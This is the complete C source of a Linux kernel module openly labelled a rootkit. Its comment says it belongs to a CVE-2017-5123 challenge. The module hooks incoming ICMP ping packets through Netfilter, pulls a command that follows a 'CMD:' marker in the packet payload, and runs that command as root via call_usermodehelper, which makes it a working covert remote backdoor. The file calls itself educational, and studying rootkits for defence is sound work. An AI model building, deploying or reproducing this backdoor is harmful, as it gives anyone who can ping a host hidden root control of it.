/*
 * rootkit.c - Loadable Kernel Module (LKM) Rootkit (Final Version)
 * 
 * Uses a Netfilter hook to intercept incoming ICMP (ping) packets.
 * If the ping data field contains "CMD:<command>", the command is
 * executed as root using call_usermodehelper() via a workqueue.
 *
 * Part of CVE-2017-5123 challenge - for educational purposes only.
 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/netfilter.h>
#include <linux/netfilter_ipv4.h>
#include <linux/ip.h>
#include <linux/icmp.h>
#include <linux/skbuff.h>
#include <linux/init.h>
#include <linux/workqueue.h>
#include <linux/slab.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Student");
MODULE_DESCRIPTION("ICMP Rootkit - Educational purposes only");

#define MAGIC_CMD "CMD:"
#define MAGIC_LEN 4

static struct nf_hook_ops icmp_hook_ops;

/* ============================================================
 * WORKQUEUE STRUCTURE
 * We use a workqueue to defer command execution from the
 * network hook (softirq context) to a safe process context.
 * This prevents the kernel from freezing/deadlocking.
 * ============================================================ */

struct cmd_work {
    struct work_struct work;
    char command[256];
};

/* This function runs in process context via the workqueue */
static void exec_cmd(struct work_struct *work)
{
    struct cmd_work *cmd = container_of(work, struct cmd_work, work);

    char *argv[] = {"/tmp/exec.sh", cmd->command, NULL};
    char *envp[] = {"HOME=/", "PATH=/sbin:/bin:/usr/sbin:/usr/bin", NULL};

    printk(KERN_INFO "rootkit: executing command: %s\n", cmd->command);
    call_usermodehelper(argv[0], argv, envp, UMH_WAIT_PROC);

    kfree(cmd);
}

/* ============================================================
 * NETFILTER HOOK FUNCTION
 * Intercepts all incoming packets and checks for ICMP pings
 * containing our magic "CMD:" prefix in the data field.
 * ============================================================ */

static unsigned int icmp_hook(void *priv,
                              struct sk_buff *skb,
                              const struct nf_hook_state *state)
{
    struct iphdr  *ip_header;
    struct icmphdr *icmp_header;
    unsigned char *data;
    int data_len;
    int i;

    ip_header = ip_hdr(skb);
    if (!ip_header)
        return NF_ACCEPT;

    /* Only process ICMP packets */
    if (ip_header->protocol != IPPROTO_ICMP)
        return NF_ACCEPT;

    /* Linearize packet data into contiguous memory */
    if (skb_linearize(skb) < 0)
        return NF_ACCEPT;

    /* Re-get headers after linearize */
    ip_header = ip_hdr(skb);
    icmp_header = (struct icmphdr *)((unsigned char *)ip_header + ip_header->ihl * 4);

    if (!icmp_header)
        return NF_ACCEPT;

    /* Accept both Echo Request (8) and Echo Reply (0) */
    if (icmp_header->type != ICMP_ECHO && icmp_header->type != ICMP_ECHOREPLY)
        return NF_ACCEPT;

    /* Get data after ICMP header */
    data = (unsigned char *)icmp_header + sizeof(struct icmphdr);
    data_len = ntohs(ip_header->tot_len) - ip_header->ihl * 4 - sizeof(struct icmphdr);

    if (data_len <= MAGIC_LEN)
        return NF_ACCEPT;

    /* Search for "CMD:" anywhere in the data */
    for (i = 0; i < data_len - MAGIC_LEN; i++) {
        if (memcmp(data + i, MAGIC_CMD, MAGIC_LEN) == 0) {
            /* Found CMD: — extract and execute the command */
            struct cmd_work *cmd;
            int cmd_len;
            int j;

            cmd = kmalloc(sizeof(struct cmd_work), GFP_ATOMIC);
            if (!cmd)
                return NF_ACCEPT;

            cmd_len = data_len - i - MAGIC_LEN;
            if (cmd_len >= (int)sizeof(cmd->command))
                cmd_len = sizeof(cmd->command) - 1;

            memcpy(cmd->command, data + i + MAGIC_LEN, cmd_len);
            cmd->command[cmd_len] = '\0';

            /* Remove trailing non-printable characters */
            for (j = cmd_len - 1; j >= 0; j--) {
                if (cmd->command[j] < 0x20 || cmd->command[j] > 0x7e)
                    cmd->command[j] = '\0';
                else
                    break;
            }

            /* Schedule command execution in process context */
            INIT_WORK(&cmd->work, exec_cmd);
            schedule_work(&cmd->work);

            return NF_ACCEPT;
        }
    }

    return NF_ACCEPT;
}

/* ============================================================
 * MODULE INIT - Called on: sudo insmod rootkit.ko
 * ============================================================ */

static int __init rootkit_init(void)
{
    icmp_hook_ops.hook     = icmp_hook;
    icmp_hook_ops.pf       = PF_INET;
    icmp_hook_ops.hooknum  = NF_INET_LOCAL_IN;
    icmp_hook_ops.priority = NF_IP_PRI_FIRST;

    nf_register_net_hook(&init_net, &icmp_hook_ops);
    printk(KERN_INFO "rootkit: module loaded, ICMP hook active\n");
    return 0;
}

/* ============================================================
 * MODULE EXIT - Called on: sudo rmmod rootkit
 * ============================================================ */

static void __exit rootkit_exit(void)
{
    nf_unregister_net_hook(&init_net, &icmp_hook_ops);
    printk(KERN_INFO "rootkit: module unloaded, ICMP hook removed\n");
}

module_init(rootkit_init);
module_exit(rootkit_exit);
